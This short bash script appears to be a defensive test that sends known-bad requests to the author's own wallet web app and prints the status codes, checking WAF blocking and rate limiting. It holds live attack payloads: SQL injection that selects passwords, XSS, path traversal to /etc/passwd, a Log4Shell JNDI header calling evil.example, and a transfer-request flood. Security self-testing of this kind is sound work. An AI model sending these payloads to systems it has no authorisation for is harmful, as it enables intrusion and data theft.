#!/bin/bash
# Safe attack simulation for Step 4: sends known-bad requests and prints the answer code.
# 200 = reached our app, 403 = blocked, 429 = rate limited, 000 = no answer at all.
# -k: the load balancer's certificate is made for Cloudflare only, so skip the name check
# when we test the raw AWS address directly (it changes nothing when going through Cloudflare).
# Usage: ./tests/attacks.sh https://wallet.sayed12.dpdns.org
URL=${1:-https://wallet.sayed12.dpdns.org}

try() {
  LABEL=$1; shift
  CODE=$(curl -sk -o /dev/null -w "%{http_code}" --max-time 10 "$@")
  printf "%-28s %s\n" "$LABEL" "$CODE"
}

echo "Target: $URL"
try "Normal visitor"         "$URL/"
try "SQL injection (union)"  "$URL/api/transactions?q=1%27%20UNION%20SELECT%20password%20FROM%20wallets"
try "SQL injection (or 1=1)" "$URL/api/transactions?q=%27%20or%201=1--"
try "XSS"                    "$URL/api/transactions?q=%3Cscript%3Ealert(1)%3C/script%3E"
try "Path traversal"         "$URL/api/transactions?q=../../etc/passwd"
try "Log4Shell header"       -H 'X-Api-Version: ${jndi:ldap://evil.example/a}' "$URL/"
try "Scanner (sqlmap)"       -A "sqlmap/1.8" "$URL/"
try "AI crawler (GPTBot)"    -A "Mozilla/5.0 (compatible; GPTBot/1.2)" "$URL/"
try "AI crawler (ClaudeBot)" -A "Mozilla/5.0 (compatible; ClaudeBot/1.0)" "$URL/"

echo
echo "Transfer flood (15 fast POSTs to /api/transfer):"
for i in $(seq 1 15); do
  printf '%s ' "$(curl -sk -o /dev/null -w '%{http_code}' --max-time 10 -X POST "$URL/api/transfer" \
    -H 'Content-Type: application/json' -d '{"from_id":1,"to_id":2,"amount":1}')"
done
echo
